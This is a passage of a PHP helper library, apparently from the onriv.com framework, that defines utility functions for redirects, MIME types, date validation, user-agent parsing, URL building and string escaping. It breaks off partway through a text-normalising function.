<?php // Shaklein Maksim | onriv.com | 01.06.2020 (c)
defined('OR_DIRECTORY_SEPARATOR') || define('OR_DIRECTORY_SEPARATOR', '/');
defined('OR_SYS_DIR') || define('OR_SYS_DIR', 'sys');
define('MY_PHP_EOL', chr(13).chr(10));



function onrRedirect($url='', $code=302) {
	if ((int)$code <= 0) { $code = 302; }
	if (!empty($url) && is_string($url)) { header("Location: " . $url, true, $code); die; }
	return false;
}// onrRedirect



if (!function_exists("mb_trim")) {
	function mb_trim($str) {
		if (!is_string($str)) { return $str; }
		$str = preg_replace("/(^\s+)|(\s+$)/us", "", $str);
		return $str;
	}
}



if (!function_exists("mb_substr")) {
	function mb_substr($str, $s, $e, $char) {
		if (!is_string($str)) { return $str; }
		return substr($str, $s, $e);
	}
}



if (!function_exists("mb_strtolower")) {
	function mb_strtolower($str, $char) {
		if (!is_string($str)) { return $str; }
		return strtolower($str);
	}
}



if (!function_exists("mb_strlen")) {
	function mb_strlen($str, $char) {
		if (!is_string($str)) { return 0; }
		return strlen($str);
	}
}



if (!function_exists('array_key_first')) {
    function array_key_first($arr=array()) {
				if (!is_array($arr)) { return null; }
        foreach($arr as $key => $unused) {
            return $key;
        }
        return null;
    }
}



function onrIsString($data='') {
	if (is_string($data)) { return true; }
	if (!is_array($data) && !is_object($data) && !is_bool($data) && !is_null($data)) { return true; }
	return false;
}



function onrMimeType($filename='') {
	if (!$filename || !is_string($filename)) { return ''; }
	if (strpos($filename, '?') !== false) {
		$a = explode('?', $filename);
		if (isset($a[0]) && !empty($a[0])) { $filename = $a[0]; }
	}
	$mime_types = array(

		'txt' => 'text/plain',
		'htm' => 'text/html',
		'html' => 'text/html',
		'php' => 'text/html',
		'css' => 'text/css',
		'js' => 'application/javascript',
		'json' => 'application/json',
		'xml' => 'application/xml',
		'swf' => 'application/x-shockwave-flash',

		// images
		'png' => 'image/png',
		'jpe' => 'image/jpeg',
		'jpeg' => 'image/jpeg',
		'jpg' => 'image/jpeg',
		'gif' => 'image/gif',
		'bmp' => 'image/bmp',
		'ico' => 'image/vnd.microsoft.icon',
		'tiff' => 'image/tiff',
		'tif' => 'image/tiff',
		'svg' => 'image/svg+xml',
		'svgz' => 'image/svg+xml',
		'webp' => 'image/webp',

		// archives
		'zip' => 'application/zip',
		'rar' => 'application/x-rar-compressed',
		'exe' => 'application/x-msdownload',
		'msi' => 'application/x-msdownload',
		'cab' => 'application/vnd.ms-cab-compressed',

		// audio
		'mp3' => 'audio/mpeg',
		'wav' => 'audio/x-wav',
		'aac' => 'audio/aac',
		'ogg' => 'audio/ogg',
		'wma' => 'audio/x-ms-wma',
		'flac' => 'audio/x-ogg-flac',

		//video
		'mov' => 'video/quicktime',
		'mpeg' => 'video/mpeg',
		'ogg' => 'video/ogg',
		'mp4' => 'video/mp4',
		'webm' => 'video/webm',
		'wmv' => 'video/video/x-ms-wmv',
		'flv' => 'video/x-flv',
		'3gp' => 'video/3gpp',
		'3gpp' => 'video/3gpp',
		'qt' => 'video/quicktime',
		'avi' => 'video/x-msvideo',
		'3g2' => 'video/3gpp2',
		'h261' => 'video/h261',
		'h263' => 'video/h263',
		'h264' => 'video/h264',
		'jpgv' => 'video/jpeg',
		'm4v' => 'video/x-m4v',
		'movie' => 'video/x-sgi-movie',

		// adobe
		'pdf' => 'application/pdf',
		'psd' => 'image/vnd.adobe.photoshop',
		'ai' => 'application/postscript',
		'eps' => 'application/postscript',
		'ps' => 'application/postscript',

		// ms office
		'doc' => 'application/msword',
		'docx' => 'application/msword',
		'rtf' => 'application/rtf',
		'xls' => 'application/vnd.ms-excel',
		'xlsx' => 'application/vnd.ms-excel',
		'csv' => 'application/vnd.ms-excel',
		'ppt' => 'application/vnd.ms-powerpoint',
		'pptx' => 'application/vnd.ms-powerpoint',

		// open office
		'odt' => 'application/vnd.oasis.opendocument.text',
		'ods' => 'application/vnd.oasis.opendocument.spreadsheet',
		
		//fonts
		'woff' => 'font/woff',
		'woff2' => 'font/woff2',
		'otf' => 'application/vnd.ms-opentype',
		'eot' => 'application/vnd.ms-fontobject',
		'ttf' => 'application/x-font-ttf'
	);
	
	$exta = explode('.', $filename);
	$ext = array_pop($exta);
	$ext = strtolower($ext);
	$ext = mb_trim($ext, 'UTF-8');

	if (isset($mime_types[$ext])) {
		return $mime_types[$ext];
	} else if (function_exists('finfo_open')) {
		$finfo = finfo_open(FILEINFO_MIME);
		$mimetype = finfo_file($finfo, $filename);
		finfo_close($finfo);
		return $mimetype;
	} else {
		return 'application/octet-stream';
	}
}// onrMimeType



if(!function_exists('mime_content_type')) {
    function mime_content_type($filename) {
        return onrMimeType($filename);
    }
}// mime_content_type



function onrGetMimeType($file='') {
	if (empty($file) || !is_string($file)) { return ''; }
	if (strpos($file, '?') !== false) {
		$a = explode('?', $file);
		if (isset($a[0]) && !empty($a[0])) { $file = $a[0]; }
	}
	$res = false;
	if (strpos($file, 'http') === 0) {
		return onrMimeType($file);
	}
	try {
		$res = mime_content_type($file);
	} catch (Exception $e) {
		//ag_log($e->getMessage());
		return onrMimeType($file);
	}
	if (!$res) {
		return onrMimeType($file);
	}
	return $res;
}// onrGetMimeType



if (!function_exists("array_key_last")) {
    function array_key_last($array) {
        if (!is_array($array) || empty($array)) {
            return NULL;
        }
        return array_keys($array)[count($array)-1];
    }
}// array_key_last



function onrMimeBrowserSupport($mime='') {
	if (empty($mime) || !is_string($mime)) { return false; }
	$ha = false;
	if (isset($_SERVER['HTTP_ACCEPT'])) { $ha = strpos($_SERVER['HTTP_ACCEPT'], $mime); }
	if ($ha !== false) { return true; }
	return false;
}// onrMimeBrowserSupport



function fileVersion($file='') {
	if (!empty($file) && is_string($file)) {
		$url = onrUrl();
		$file = str_replace($url['main'], '', $file);
		if (file_exists($file)) { return filectime($file); }
		if (strpos($file, 'http') === 0) { return date('mY'); }
	}
	return time();
}// fileVersion



function correctDirPath($path='') {
	if (onrEmpty($path) || !is_string($path)) { return ''; }
	if (substr($path, -1) == OR_DIRECTORY_SEPARATOR) { return $path; }
	$path = $path . OR_DIRECTORY_SEPARATOR;
	return $path;
}// correctDirPath



function onrWithNull($s=0) { $s = (int)$s; if ($s < 10) { return '0' + $s; } return $s; }



function onrTime($s='') {
	if (empty($s) || !is_string($s)) { return date('H:i:s'); }
	$s = onrTrim($s);
	if (strpos($s, ' ') > 0) {
		$a = explode(' ', $s);
		if ($a[1]) { $s = $a[1]; }
	}
	$s = onrTextCut($s, 8);
	if (mb_strlen($s, 'UTF-8') == 5) { $s = $s . ':00'; }
	$res = false;
	$pattern = "/\d{2}:\d{2}:\d{2}/";
	if (preg_match($pattern, $s, $matches)) {
		$a = explode(':', $matches[0]);
		if (isset($a[0]) && isset($a[1]) && isset($a[2])) {
			if ((int)$a[0] >= 0 && (int)$a[0] < 24 && (int)$a[1] >= 0 && (int)$a[1] < 60 && (int)$a[2] >= 0 && (int)$a[2] < 60) {
				$res = $matches[0];
			}
		}
	}
	return $res;
}// onrTime



function onrCheckTime($s='') {
	if (empty($s) || !is_string($s)) { return false; }
	return onrTime($s);
}



function onrCheckDate($s='', $f=false) {
	if (empty($s) || !is_string($s)) { return false; }
	$s = onrTrim($s);
	if (strlen($s) != 10) { return false; }
	if (empty($f) || !onrIsString($f)) {
		$f = '-';
		if (strpos($s, '.') !== false) { $f = '.'; }
		if (strpos($s, '/') !== false) { $f = '/'; }
	}
	$a = explode($f, $s);
	if (isset($a[0]) && isset($a[1]) && isset($a[2])) {
		if ($f == '-' && (int)$a[0] > 0 && (int)$a[1] > 0 && (int)$a[1] < 13 && (int)$a[2] > 0 && (int)$a[2] < 32) {
			return true;
		}
		if ($f == '.' && (int)$a[2] > 0 && (int)$a[1] > 0 && (int)$a[1] < 13 && (int)$a[0] > 0 && (int)$a[0] < 32) {
			return true;
		}
		if ($f == '/' && (int)$a[2] > 0 && (int)$a[1] > 0 && (int)$a[0] < 13 && (int)$a[0] > 0 && (int)$a[1] < 32) {
			return true;
		}
	} 
	return false;
}// onrCheckDate



function onrCheckDateTime($s='') { // d.m.Y H:i:s || Y-m-d H:i:s
	if (onrEmpty($s) || !is_string($s)) { return false; }
	$a = explode(' ', $s); 
	if (isset($a[2])) { return false; }
	if (isset($a[0]) && isset($a[1]) && !empty($a[0]) && !empty($a[1])) {
	    if (onrCheckDate($a[0]) && onrCheckTime($a[1])) { return true; }
	}
	return false;
}// onrCheckDateTime



function onrDate($s='', $format='Y-m-d') {
	if ($format != 'Y-m-d' && $format != 'Y-m-d H:i:s' && $format != 'd.m.Y' && $format != 'd.m.Y H:i:s' && $format != 'H:i:s') { $format = 'Y-m-d'; }
	if (empty($s) || !is_string($s)) { return date($format); }
	$s = onrTrim($s);
	$s = onrTextCut($s, 19);

	if (mb_strlen($s, 'UTF-8') == 16) { $s = $s . ':00'; }
	$res = false;
	
	$pattern1 = "/\d{4}\-\d{2}\-\d{2}/";
	$pattern2 = "/\d{4}\-\d{2}\-\d{2} \d{2}:\d{2}:\d{2}/";
	
	$pattern3 = "/\d{2}\.\d{2}\.\d{4}/";
	$pattern4 = "/\d{2}\.\d{2}\.\d{4} \d{2}:\d{2}:\d{2}/";
	
	$pattern5 = "/\d{2}:\d{2}:\d{2}/";
	
	if (preg_match($pattern1, $s, $matches)) {
	   if (onrCheckDate($matches[0])) { $res = date($format, strtotime($matches[0])); }
	}
	if (preg_match($pattern2, $s, $matches)) {
		$a = explode(' ', $matches[0]);
		if (isset($a[0]) && isset($a[1]) && onrCheckDate($a[0]) && onrTime($a[1])) {
			$res = date($format, strtotime($matches[0]));
		}
	}
	if (preg_match($pattern3, $s, $matches)) {
		if (onrCheckDate($matches[0], '.')) { $res = date($format, strtotime($matches[0])); }
	}
	if (preg_match($pattern4, $s, $matches)) {
		$a = explode(' ', $matches[0]);
		if (isset($a[0]) && isset($a[1]) && onrCheckDate($a[0], '.') && onrTime($a[1])) {
			$res = date($format, strtotime($matches[0]));
		}
	}
	if ($res === false && preg_match($pattern5, $s, $matches)) {
		if (onrTime($matches[0])) { $res = date($format, strtotime($matches[0])); }
	}
	return $res;
}// onrDate



function onrDatesPeriod($s, $dlm=' - ') {
	$res = array();
	if (onrEmpty($s) || !onrIsString($s)) { return $res; }
	//$a = explode($dlm, $s);
	$a = onrToArray($s, $dlm); 
	$from = false;
	$to = false;
	if (isset($a[0]) && !empty($a[0]) && onrCheckDate($a[0])) { $from = new DateTime($a[0]); }
	if (isset($a[1]) && !empty($a[1]) && onrCheckDate($a[1])) { $to = new DateTime($a[1]); }
	if (!$to) { 
		if ($from) { return array($from->format('Y-m-d')); }
	}
	if ($from && $to) {
		$period = new DatePeriod($from, new DateInterval('P1D'), $to);
		$res = array_map(function($item){ return $item->format('Y-m-d'); }, iterator_to_array($period));
		array_push($res, $to->format('Y-m-d'));
	}
	
	return $res;
}// onrPeriod



function removeAllShit($s='', $r='') {
	if (empty($s) || $s && !onrIsString($s)) { return ''; }
	if (empty($r) || $r && !onrIsString($r)) { $r = ''; }
	return str_replace(array("[","]","-","+","%","&","!","#","?","'","`","~","<",">",":",";","@","№","$","*","/","\\","(",")",".",",","{","}","=",'"'), $r, $s);
}// removeAllShit



function onrUniqID($lenght=16) {
	$res = '';
	$bytes = false;
    if (function_exists("random_bytes")) {
        $bytes = random_bytes(ceil($lenght / 2));
    } else if (function_exists("openssl_random_pseudo_bytes")) {
        $bytes = openssl_random_pseudo_bytes(ceil($lenght / 2));
    } else {
        throw new Exception("no cryptographically secure random function available");
    }
    if ($bytes) { $res = substr(bin2hex($bytes), 0, $lenght); }
	$res = md5($res . microtime());
	return $res;
}// onrUniqID



function onrFilesCount($dir='', $type='') {
	$res = 0;
	if (empty($dir)) { return $res; }
	if (is_array($dir) || is_object($dir) || is_bool($dir)) { return $res; }
	if (substr($dir, -1) != OR_DIRECTORY_SEPARATOR) { $dir = $dir . OR_DIRECTORY_SEPARATOR; }
	if (!is_dir($dir)) { return $res; }
	$files = false;
	if (!empty($type) && is_string($type)) {
		$type = str_replace('.', '', $type);
		if ($type == 'dir') {
			$files = glob($dir . '*', GLOB_ONLYDIR); 
		} else {
			$files = glob($dir . '*.' . $type);
		}
	} else {
		$files = glob($dir . '*');
	}
	if ($files !== false) { 
		$res = count($files);
	} 
	return $res;
}// onrFilesCount



function onrSysDir($depth=5) {
	$sysDir = '';
	if (!empty($depth) && !is_int($depth)) { $depth = 5; }
	if (!empty($depth) && is_int($depth) && $depth < 2) { $depth = 5; }
	if (defined('OR_SYS_DIR')) { 
		$sysDir = OR_SYS_DIR; 
		if (empty($sysDir)) { $sysDir = '.' . OR_DIRECTORY_SEPARATOR; }
		if ($sysDir == '.' . OR_DIRECTORY_SEPARATOR) { return $sysDir; }
		if (!is_dir($sysDir)) {
			$path = '';
			for ($i = 0; $i <= $depth; $i++) {
				$path = '..' . OR_DIRECTORY_SEPARATOR . $path; 
				if (is_dir($path . $sysDir)) { return $path . $sysDir . OR_DIRECTORY_SEPARATOR; break; }
			}
		} else {
			return $sysDir . OR_DIRECTORY_SEPARATOR;
		}
	}
	return '.' . OR_DIRECTORY_SEPARATOR;
}// onrSysDir



function onrUserAgent($u_agent=null) {
	$_PLATFORM        = 'platform';
	$_BROWSER         = 'browser';
	$_BROWSER_VERSION = 'version';
	if($u_agent === null && isset($_SERVER['HTTP_USER_AGENT'])) {
		$u_agent = (string)$_SERVER['HTTP_USER_AGENT'];
	}
	$platform = null;
	$browser  = null;
	$version  = null;
	$return = [ $_PLATFORM => &$platform, $_BROWSER => &$browser, $_BROWSER_VERSION => &$version ];
	if(!$u_agent) {
		return $return;
	}
	if( preg_match('/\((.*?)\)/m', $u_agent, $parent_matches) ) {
		preg_match_all(<<<'REGEX'
/(?P<platform>BB\d+;|Android|Adr|Symbian|Sailfish|CrOS|Tizen|iPhone|iPad|iPod|Linux|(?:Open|Net|Free)BSD|Macintosh|
Windows(?:\ Phone)?|Silk|linux-gnu|BlackBerry|PlayBook|X11|(?:New\ )?Nintendo\ (?:WiiU?|3?DS|Switch)|Xbox(?:\ One)?)
(?:\ [^;]*)?
(?:;|$)/imx
REGEX
			, $parent_matches[1], $result);
		$priority = [ 'Xbox One', 'Xbox', 'Windows Phone', 'Tizen', 'Android', 'FreeBSD', 'NetBSD', 'OpenBSD', 'CrOS', 'X11', 'Sailfish' ];
		$result[$_PLATFORM] = array_unique($result[$_PLATFORM]);
		if( count($result[$_PLATFORM]) > 1 ) {
			if( $keys = array_intersect($priority, $result[$_PLATFORM]) ) {
				$platform = reset($keys);
			} else {
				$platform = $result[$_PLATFORM][0];
			}
		} elseif( isset($result[$_PLATFORM][0]) ) {
			$platform = $result[$_PLATFORM][0];
		}
	}
	if( $platform == 'linux-gnu' || $platform == 'X11' ) {
		$platform = 'Linux';
	} elseif( $platform == 'CrOS' ) {
		$platform = 'Chrome OS';
	} elseif( $platform == 'Adr' ) {
		$platform = 'Android';
	} elseif( $platform === null ) {
		if(preg_match_all('%(?P<platform>Android)[:/ ]%ix', $u_agent, $result)) {
			$platform = $result[$_PLATFORM][0];
		}
	}
	preg_match_all(<<<'REGEX'
%(?P<browser>Camino|Kindle(\ Fire)?|Firefox|Iceweasel|IceCat|Safari|MSIE|Trident|AppleWebKit|
TizenBrowser|(?:Headless)?Chrome|YaBrowser|Vivaldi|IEMobile|Opera|OPR|Silk|Midori|(?-i:Edge)|EdgA?|CriOS|UCBrowser|Puffin|
OculusBrowser|SamsungBrowser|SailfishBrowser|XiaoMi/MiuiBrowser|
Baiduspider|Applebot|Facebot|Googlebot|YandexBot|bingbot|Lynx|Version|Wget|curl|
Valve\ Steam\ Tenfoot|
NintendoBrowser|PLAYSTATION\ (?:\d|Vita)+)
\)?;?
(?:[:/ ](?P<version>[0-9A-Z.]+)|/[A-Z]*)%ix
REGEX
		, $u_agent, $result);
	// If nothing matched, return null (to avoid undefined index errors)
	if( !isset($result[$_BROWSER][0], $result[$_BROWSER_VERSION][0]) ) {
		if( preg_match('%^(?!Mozilla)(?P<browser>[A-Z0-9\-]+)(/(?P<version>[0-9A-Z.]+))?%ix', $u_agent, $result) ) {
			return [ $_PLATFORM => $platform ?: null, $_BROWSER => $result[$_BROWSER], $_BROWSER_VERSION => empty($result[$_BROWSER_VERSION]) ? null : $result[$_BROWSER_VERSION] ];
		}
		return $return;
	}
	if( preg_match('/rv:(?P<version>[0-9A-Z.]+)/i', $u_agent, $rv_result) ) {
		$rv_result = $rv_result[$_BROWSER_VERSION];
	}
	$browser = $result[$_BROWSER][0];
	$version = $result[$_BROWSER_VERSION][0];
	$lowerBrowser = array_map('strtolower', $result[$_BROWSER]);
	$find = function ( $search, &$key = null, &$value = null ) use ( $lowerBrowser ) {
		$search = (array)$search;
		foreach( $search as $val ) {
			$xkey = array_search(strtolower($val), $lowerBrowser);
			if( $xkey !== false ) {
				$value = $val;
				$key   = $xkey;
				return true;
			}
		}
		return false;
	};
	$findT = function ( array $search, &$key = null, &$value = null ) use ( $find ) {
		$value2 = null;
		if( $find(array_keys($search), $key, $value2) ) {
			$value = $search[$value2];
			return true;
		}
		return false;
	};
	$key = 0;
	$val = '';
	if( $findT([ 'OPR' => 'Opera', 'Facebot' => 'iMessageBot', 'UCBrowser' => 'UC Browser', 'YaBrowser' => 'Yandex', 'Iceweasel' => 'Firefox', 'Icecat' => 'Firefox', 'CriOS' => 'Chrome', 'Edg' => 'Edge', 'EdgA' => 'Edge', 'XiaoMi/MiuiBrowser' => 'MiuiBrowser' ], $key, $browser) ) {
		$version = is_numeric(substr($result[$_BROWSER_VERSION][$key], 0, 1)) ? $result[$_BROWSER_VERSION][$key] : null;
	} elseif( $find('Playstation Vita', $key, $platform) ) {
		$platform = 'PlayStation Vita';
		$browser  = 'Browser';
	} elseif( $find([ 'Kindle Fire', 'Silk' ], $key, $val) ) {
		$browser  = $val == 'Silk' ? 'Silk' : 'Kindle';
		$platform = 'Kindle Fire';
		if( !($version = $result[$_BROWSER_VERSION][$key]) || !is_numeric($version[0]) ) {
			$version = $result[$_BROWSER_VERSION][array_search('Version', $result[$_BROWSER])];
		}
	} elseif( $find('NintendoBrowser', $key) || $platform == 'Nintendo 3DS' ) {
		$browser = 'NintendoBrowser';
		$version = $result[$_BROWSER_VERSION][$key];
	} elseif( $find('Kindle', $key, $platform) ) {
		$browser = $result[$_BROWSER][$key];
		$version = $result[$_BROWSER_VERSION][$key];
	} elseif( $find('Opera', $key, $browser) ) {
		$find('Version', $key);
		$version = $result[$_BROWSER_VERSION][$key];
	} elseif( $find('Puffin', $key, $browser) ) {
		$version = $result[$_BROWSER_VERSION][$key];
		if( strlen($version) > 3 ) {
			$part = substr($version, -2);
			if( ctype_upper($part) ) {
				$version = substr($version, 0, -2);
				$flags = [ 'IP' => 'iPhone', 'IT' => 'iPad', 'AP' => 'Android', 'AT' => 'Android', 'WP' => 'Windows Phone', 'WT' => 'Windows' ];
				if( isset($flags[$part]) ) {
					$platform = $flags[$part];
				}
			}
		}
	} elseif( $find([ 'Applebot', 'IEMobile', 'Edge', 'Midori', 'Vivaldi', 'OculusBrowser', 'SamsungBrowser', 'Valve Steam Tenfoot', 'Chrome', 'HeadlessChrome', 'SailfishBrowser' ], $key, $browser) ) {
		$version = $result[$_BROWSER_VERSION][$key];
	} elseif( $rv_result && $find('Trident') ) {
		$browser = 'MSIE';
		$version = $rv_result;
	} elseif( $browser == 'AppleWebKit' ) {
		if( $platform == 'Android' ) {
			$browser = 'Android Browser';
		} elseif( strpos((string)$platform, 'BB') === 0 ) {
			$browser  = 'BlackBerry Browser';
			$platform = 'BlackBerry';
		} elseif( $platform == 'BlackBerry' || $platform == 'PlayBook' ) {
			$browser = 'BlackBerry Browser';
		} else {
			$find('Safari', $key, $browser) || $find('TizenBrowser', $key, $browser);
		}
		$find('Version', $key);
		$version = $result[$_BROWSER_VERSION][$key];
	} elseif( $pKey = preg_grep('/playstation \d/i', $result[$_BROWSER]) ) {
		$pKey = reset($pKey);
		$platform = 'PlayStation ' . preg_replace('/\D/', '', $pKey);
		$browser  = 'NetFront';
	}
	return $return;
}// onrUserAgent



function onrClient() {
	$res = array();
	$res['ip'] = '';
	$res['user_agent'] = '';
	$res['browser'] = '';
	//if (function_exists('get_browser')) { $res['browser'] = get_browser(); }
	if (isset($_SERVER['HTTP_X_REAL_IP'])) {
		$res['ip'] = $_SERVER['HTTP_X_REAL_IP'];
	}
	if (empty($res['ip'])) { $res['ip'] = $_SERVER['REMOTE_ADDR']; }
	if (isset($_POST['OR_REAL_IP']) && !onrEmpty($_POST['OR_REAL_IP']) && onrIsString($_POST['OR_REAL_IP'])) {
		$res['ip'] = $_POST['OR_REAL_IP'];
		$res['ip'] = str_replace('\r\n', '', $res['ip']);
		$res['ip'] = htmlspecialchars($res['ip'], ENT_QUOTES, 'UTF-8'); 
	}
	if (isset($_SERVER['HTTP_USER_AGENT'])) { 
		$res['user_agent'] = $_SERVER['HTTP_USER_AGENT'];
		//if (!$res['browser'] && function_exists('get_browser')) { $res['browser'] = get_browser($res['user_agent'], true); }
		if (!$res['browser']) { $res['browser'] = onrUserAgent($res['user_agent']); }
		$res['user_agent'] = str_replace('\r\n', '', $res['user_agent']);
	}
	$res['referer'] = '';
	if (isset($_SERVER['HTTP_REFERER'])) { 
		$res['referer'] = $_SERVER['HTTP_REFERER']; 
		$res['referer'] = str_replace('\r\n', '', $res['referer']);
	}	
	return $res;
}// onrClient



function myHomeUrl() {
	$res = './';
	$protocol = 'http://';
	$self = '';
	$name = '';
	if (isset($_SERVER['HTTPS']) && !empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] != 'off' || isset($_SERVER['HTTP_HTTPS']) && !empty($_SERVER['HTTP_HTTPS']) && $_SERVER['HTTP_HTTPS'] != 'off') { $protocol = 'https://'; }
	if (isset($_SERVER['PHP_SELF'])) { $self = $_SERVER['PHP_SELF']; }
	if (isset($_SERVER['SERVER_NAME'])) { $name = $_SERVER['SERVER_NAME']; }
	if (!empty($name) && !empty($self)) { $res = $protocol . $name . $self; }
	$res = str_replace('index.php', '', $res);
	if (mb_substr($res, -1) != '/') { $res = $res . '/'; }
	return $res;
}// myHomeUrl



function onrUrl($port=false) {
	$res = array(
		'protocol' => '',
		'url' => '',
		'get' => '',
		'dir' => '',
		'root' => '',
		'home' => '',
		'self' => '',
		'name' => '',
		'host' => '',
		'port' => '',
		'path' => '',
		'ip' => '',
		'script' => '',
		'request' => '',
		'main' => '',
		'sys' => onrSysDir(),
		'basename' => basename(__FILE__),
		'temp' => ''
	);
	$res['protocol'] = 'http://';
	if (isset($_SERVER['HTTPS']) && !empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] != 'off' || isset($_SERVER['HTTP_HTTPS']) && !empty($_SERVER['HTTP_HTTPS']) && $_SERVER['HTTP_HTTPS'] != 'off') { $res['protocol'] = 'https://'; }
	if (isset($_SERVER['HTTP_HOST'])) { $res['host'] = $_SERVER['HTTP_HOST']; }
	if (isset($_SERVER['PHP_SELF'])) { $res['self'] = $_SERVER['PHP_SELF']; }
	if (isset($_SERVER['SERVER_NAME'])) { 
		$res['name'] = $_SERVER['SERVER_NAME']; 
	} else {
		$res['name'] = str_replace('www.', '', $res['host']);
	}
	if (function_exists('mb_strtolower')) { 
		$res['name'] = mb_strtolower($res['name'], 'UTF-8'); 
	} else { 
		$res['name'] = strtolower($res['name']); 
	}
	$res['name'] = str_replace('www.', '', $res['name']);
	if (isset($_SERVER['SERVER_ADDR'])) { $res['ip'] = $_SERVER['SERVER_ADDR']; }
	if (isset($_SERVER['SERVER_PORT'])) { $res['port'] = $_SERVER['SERVER_PORT']; }
	if (isset($_SERVER['SCRIPT_FILENAME'])) {
		$res['temp'] = explode(OR_DIRECTORY_SEPARATOR, $_SERVER['SCRIPT_FILENAME']);
		$res['script'] = array_pop($res['temp']);
	}
	$res['path'] = str_replace($res['script'], '', $res['self']);
	if (isset($_SERVER['REQUEST_URI'])) {
		$res['request'] = $_SERVER['REQUEST_URI'];
		$res['request'] = str_replace(array($res['path'], $res['script']), '', $res['request']);
		$res['temp'] = '';
		$res['temp'] = str_replace('&amp;', '&', $res['request']); 
		list($u, $q) = array_pad(explode('?', $res['temp']), 2, ''); 
		parse_str($q, $res['get']);
	}
	$res['root'] = $res['protocol'] . $res['name'];
	$res['home'] = $res['protocol'] . $res['name'] . $res['self'];
	$res['home'] = str_replace('index.php', '', $res['home']);
	$res['home'] = str_replace($res['script'], '', $res['home']);
	if (mb_substr($res['root'], -1) != '/') { $res['root'] = $res['root'] . '/'; }
	if (mb_substr($res['home'], -1) != '/') { $res['home'] = $res['home'] . '/'; }
	$res['main'] = $res['home'];
	if (strpos($res['sys'], '..' . OR_DIRECTORY_SEPARATOR) !== false) {
		$a = explode('..' . OR_DIRECTORY_SEPARATOR, $res['sys']);
		array_pop($a);
		$c = sizeof($a);
		$a = explode(OR_DIRECTORY_SEPARATOR, $res['home']);
		$a = array_diff($a, array(''));
		$c = sizeof($a) - $c;
		$a = array_slice($a, 0, $c);
		$c = '';
		foreach($a as $i => $v) {
			if ($v == 'http:' || $v == 'https:') { 
				$c .= $v . '//'; 
			} else {
				$c .= $v . '/';
			}
		}
		$res['main'] = $c;
	}
	$res['temp'] = onrToArray($res['path'], '/');
	$res['dir'] = array_pop($res['temp']);
	$res['temp'] = '';
	if ($res['script'] != 'index.php') { $res['temp'] = $res['script']; }
	$res['url'] = $res['protocol'] . $res['name'] . $res['path'] . $res['temp'] . $res['request'];
	if ($port && $res['port']) {
		$res['url'] = $res['protocol'] . $res['name'] . ':' . $res['port'] . $res['path'] . $res['temp'] . $res['request'];
	}
	unset($res['temp']);
	$res['homedir'] = str_replace(array($res['protocol'].$res['host'], 'www.', OR_DIRECTORY_SEPARATOR . $res['script']), '', $res['home']);
	return $res;
}// onrUrl



function onrShowUrl($url='') {
	if (empty($url) || !is_string($url)) { return ''; }
	if (function_exists('idn_to_utf8') && strpos($url, 'xn--') === 0) {
		$url = idn_to_utf8($url);
	}
	return $url;
}// onrShowUrl



function onrRequestGet($url='') {
	$url = str_replace('&amp;', '&', $url); 
    list($url_part, $qs_part) = array_pad(explode('?', $url), 2, ''); 
	parse_str($qs_part, $qs_vars);
	return $qs_vars;
}// onrRequestGet



function onrDeleteGet($url='', $name='', $amp=false) {
    $url = str_replace('&amp;', '&', $url); 
    list($url_part, $qs_part) = array_pad(explode('?', $url), 2, ''); 
    parse_str($qs_part, $qs_vars); 
    unset($qs_vars[$name]);
    if (count($qs_vars) > 0) { 
		$url = $url_part.'?'.http_build_query($qs_vars); 
		if ($amp) { $url = str_replace('&amp;', '&', $url); }
    } else { 
		$url = $url_part; 
	}
    return $url; 
}// onrDeleteGet



function onrAddGet($array=array(), $amp=false, $key='') {
	$res = '';
	$a = '&';
	foreach ($array as $k => $v) {
		$name = $k;
		if (!empty($key)) { $name = $key . '[' . $k . ']'; }
		if (!empty($v)) {
			if (is_array($v)) {
				$res .= onrAddGet($v, $amp, $name) . $a;
			} else {
				$res .= $name . '=' . $v . $a;
			}
		} else {
			$res .= $name . $a;
		}
	}
	if (!empty($res)) { 
		//$res = substr($res, 0, -1); 
		if ($res[mb_strlen($res, 'UTF-8') - 1] == '&') { $res = mb_substr($res , 0, -1, 'UTF-8'); }
	}
	if ($amp) { $res = str_replace($a, '&', $res); }
	return $res;
}// onrAddGet



function onrGetChar($url, $amp=false) {
	$res = '';
	if (strpos($url, '?') === false) { $res = '?'; } else { $res = '&'; if ($amp) { $res = '&'; } }
	return $res;
}// onrGetChar



function onrSessionName() {
	$p = array('www' => false, 'index' => false);
	$url = onrUrl($p);
	$res = $url['root'];
	$res = str_replace($url['protocol'], '', $res);
	$res = str_replace(OR_DIRECTORY_SEPARATOR, '_', $res);
	$res = str_replace('.', '', $res);
	$res = md5($res);
	return $res;
}// onrSessionName



function onrEscapeQuotes($str='') {
    if ($str === 0 || $str === '0') { return 0; }
	if (empty($str)) { return ''; }
	if (!onrIsString($str)) { return ''; }
	return addslashes($str);	
}// onrEscapeQuotes



function onrEscapeSlashes($str='') {
    if ($str === 0 || $str === '0') { return 0; }
	if (empty($str)) { return ''; }
	if (!onrIsString($str)) { return ''; }
	$str = str_replace('\"', '"', $str);
	$str = str_replace("\'", "'", $str);
	return $str;
}// onrEscapeSlashes



function onrBackSlash($str='') {
    if ($str === 0 || $str === '0') { return 0; }
	if (empty($str)) { return ''; }
	if (!onrIsString($str)) { return ''; }

	$str = str_replace('\\', '&#92;', $str);
	//$str = str_replace('\\', '&bsol;', $str);
	return $str;
}// onrBackSlash



function onrRemoveSpace($str='') {
    if ($str === 0 || $str === '0') { return 0; }
	if (is_array($str) || is_object($str) || empty($str)) { $str = ''; }
	$str = (string)$str;
	if (!empty($str) && !is_array($str)) { $str = preg_replace('/\s/', '', $str); }
	return $str;
}// onrRemoveSpace



function onrTrim($string='', $trim_chars = '\s') {
	if (!onrIsString($string)) { return $string; }
	if (onrEmpty($string)) { return $string; }
	$string = preg_replace('/[\s]{2,}/', ' ', $string);
	$string = str_replace(array('&#8203;','&ZerroWidthSpace;'), '', $string);
	$string = str_replace("\xE2\x80\x8B", "", $string);
	$string = str_replace("\xE2\x80\x8C", "", $string);
    return preg_replace('/^['.$trim_chars.']*(?U)(.*)['.$trim_chars.']*$/u', '\\1',$string);
}// onrTrim



function onrNormalText($str='') {
	if ($str === 0 || $str === '0') { return 0; }
	if (empty($str)) { return ''; }
	if (!is_string($str)) { return ''; }
	$str = preg_replace('!/\*[^*]*\*+([^/][^*]*\*+)*/!', '', $str);
	$str = str_replace("\t", '', $str);
	$str = preg_replace('| +|', ' ',  $str);
	$str = preg_replace('/[\s]{2,}/', ' ', $str);	
	$str = preg_replace('/\s/', ' ', $str);
